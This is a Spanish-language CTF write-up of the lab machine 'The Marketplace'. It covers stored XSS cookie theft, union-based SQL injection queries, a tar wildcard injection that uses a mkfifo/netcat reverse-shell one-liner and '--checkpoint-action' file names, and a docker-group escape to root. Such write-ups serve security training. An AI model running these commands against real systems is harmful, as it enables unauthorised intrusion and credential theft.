# The Marketplace

## Resumen

Es una máquina de dificultad media en la que se trabaja XSS, SQL injection, tar wildcard injection y escalada de privilegios vía docker.


## Enumeración

Empiezo haciendo un ping para saber que SO usa.
`ping -c 1 <vmip>`
`64 bytes from <vmip>: icmp_seq=1 ttl=62 time=34.8 ms`

Con esto sé que es una máquina linux.

Sigo enumerando puertos con nmap.
`nmap -sVC -p- --min-rate 5000  <vmip>  -oG nmap`
```text
Host is up (0.029s latency).
Not shown: 65533 filtered tcp ports (no-response)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 c8:3c:c5:62:65:eb:7f:5d:92:24:e9:3b:11:b5:23:b9 (RSA)
|   256 06:b7:99:94:0b:09:14:39:e1:7f:bf:c7:5f:99:d3:9f (ECDSA)
|_  256 0a:75:be:a2:60:c6:2b:8a:df:4f:45:71:61:ab:60:b7 (ED25519)
80/tcp open  http    nginx 1.19.2
| http-robots.txt: 1 disallowed entry 
|_/admin
|_http-title: The Marketplace
|_http-server-header: nginx/1.19.2
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Puertos abiertos `22/ssh`, `80/nginx`, como todavía no tenemos nada para el ssh empiezo por el puerto 80.

## Análisis puerto 80

Empiezo entrando a la web para ver que tiene.

![Pagina principal de The Marketplace](Imagenes/web-principal.png)

Veo que es una web en la que puedes comprar y vender articulos, empiezo registrándome en la web.

### Explotación

Al probar la función de subir un artículo me pareció sospechosa así que probé para ver si era vulnerable a XSS.

![Prueba de XSS en el formulario de subir articulo](Imagenes/xss-formulario.png)
![Alert ejecutado confirmando el XSS](Imagenes/xss-alert.png)

Y funcionó, ahora con esto me queda probar si podemos robar las cookies para conseguir acceso a una cuenta de mayores privilegios.

Empiezo poniendo el listener:
`nc -lvnp 4444`

Ahora subo el artículo con el payload:
![Payload de robo de cookie subido como articulo](Imagenes/payload-cookie.png)


Una vez subido el artículo me llegaron algunas peticiones pero eran mías hasta que usé la función de reportar el artículo a los administradores y así conseguí una cookie diferente.

Al probar la cookie veo que es de un administrador ya que tengo un panel de administración para ver y borrar los usuarios, también encontramos la primera flag en el panel.

`http://<vmip>/admin?user=2`

Al ver la URL veo que puede ser vulnerable a SQL injection así que pruebo `'`.

`## Error: ER_PARSE_ERROR: You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''' at line 1`


Veo que salta un error de `MySQL` así que empiezo a listar las columnas con ORDER By.

`http://<vmip>/admin?user=1 UNION SELECT 1,2,3,4` 

Con 4 no me dio error así que ya sé que son 4 columnas.

Ahora empiezo sacando el nombre de la base de datos, cambio a `user=0` porque ese id no existe, así la consulta original no devuelve ninguna fila y solo me queda el resultado de mi `UNION`, sin mezclarse con los datos reales.

`http://<vmip>/admin?user=0 UNION SELECT 1,database(),3,4`

Y nos da `marketplace`.

Ya con el nombre de la base de datos sigo con las tablas.
`http://<vmip>/admin?user=0 UNION SELECT 1,group_concat(table_name),3,4  FROM information_schema.tables WHERE table_schema = 'marketplace'`

Nos da `User items,messages,users`.

Ya que user items lo tenemos a la vista ya, la siguiente tabla con la que sigo es con `messages`.

`http://<vmip>/admin?user=0 UNION SELECT 1,group_concat(column_name),3,4 FROM information_schema.columns WHERE table_name = 'messages'`

Nos da `id,is_read,message_content,user_from,user_to`. 

Voy a filtrar por `user_to` y `message_content`
`http://<vmip>/admin?user=0 UNION SELECT 1,group_concat(user_to,':',message_content SEPARATOR '<br>'),3,4 FROM messages`


![Mensajes extraidos de la tabla messages via SQLi](Imagenes/mensajes-sqli.png)

Veo que le mandan a `User 3` un mensaje de que le cambiaron la contraseña del ssh y en el panel pone que `User 3` es `Jake` así que pruebo a iniciar sesión por ssh con su usuario y la contraseña encontrada ahora. 



## Escalada de privilegios

`ssh jake@<vmip>`

Una vez conseguido el acceso inicial como jake empiezo a buscar vectores para escalar privilegios.

Primero vemos la flag del usuario en `user.txt`.
`THM{c3648ee7af136967**********}`

Empiezo con `sudo -l`.

```bash
sudo -l

User jake may run the following commands on the-marketplace:
    (michael) NOPASSWD: /opt/backups/backup.sh

```

Veo algo interesante, empiezo viendo el contenido del script.

```bash
cat /opt/backups/backup.sh

#!/bin/bash
echo "Backing up files...";
tar cf /opt/backups/backup.tar *

```


Veo que es vulnerable a `tar wildcard injection` ya que el tar acaba con `*`.

Empiezo moviéndome al directorio elegido con el script.

`cd  /opt/backups/`

Creo el script.

`echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <vmip> 4444 >/tmp/f" > shell.sh`

Creo los archivos con los nombres de las wildcards:

```bash
jake@the-marketplace:/opt/backups$ touch -- "--checkpoint-action=exec=sh shell.sh"
jake@the-marketplace:/opt/backups$ touch -- "--checkpoint=1"
```

Pongo el listener.

`nc -lvnp 4444`

Borro la backup ya creada ya que sino no se puede ejecutar correctamente el script ya que salta un error y ejecuto el script.

`rm backup.tar`

`sudo -u michael ./backup.sh`


Consiguiendo acceso como michael

```text
$ id
uid=1002(michael) gid=1002(michael) groups=1002(michael),999(docker)
$ 
```

Al ver el id veo que michael está en el grupo de docker, así que empiezo listando los contenedores. 

```text
$ docker ps
CONTAINER ID        IMAGE                        COMMAND                  CREATED             STATUS              PORTS                     NAMES
49ecb0cfeba8        nginx                        "/docker-entrypoint.…"   6 years ago         Up 2 hours          0.0.0.0:80->80/tcp        themarketplace_nginx_1
3c6f21da8043        themarketplace_marketplace   "bash ./start.sh"        6 years ago         Up 2 hours          0.0.0.0:32768->3000/tcp   themarketplace_marketplace_1
59c54f4d0f0c        mysql                        "docker-entrypoint.s…"   6 years ago         Up 2 hours          3306/tcp, 33060/tcp       themarketplace_db_1
$ 

```

Veo que hay un contenedor personalizado.


Veo que se puede escalar privilegios vía docker así que uso el comando de `GTFOBins`, montando la raíz del host dentro de un contenedor y haciendo `chroot` a ella consigo acceso root al sistema completo. 

Antes de usar el comando pongo el TTY con:
`script /dev/null -c bash`

Ejecuto el comando.
`docker run -v /:/mnt --rm -it alpine chroot /mnt sh`


Compruebo los permisos.

```text
# id
id
uid=0(root) gid=0(root) groups=0(root),1(daemon),2(bin),3(sys),4(adm),6(disk),10(uucp),11,20(dialout),26(tape),27(sudo)
```

Una vez veo que soy root voy a `/root` a ver la flag y así dando por terminada la máquina.

```bash
cd /root
cat root.txt
THM{d4f76179c80c0dcf********}
```



## Flujo de ataque 

1. **Enumeración:** Se encuentran vía nmap los puertos `22/ssh` y `80/nginx`.
2. **Análisis puerto 80:** Se entra a la web y se consigue la cuenta de un administrador al robar su cookie vía XSS y se consigue el acceso inicial vía ssh con el usuario `jake` al llevar a cabo una SQL injection y conseguir sus credenciales.
3. **Escalada de privilegios:** Se consigue escalar de `jake` a `michael` al abusar de `tar wildcard injection` y se consigue escalar de `michael` a `root` mediante docker.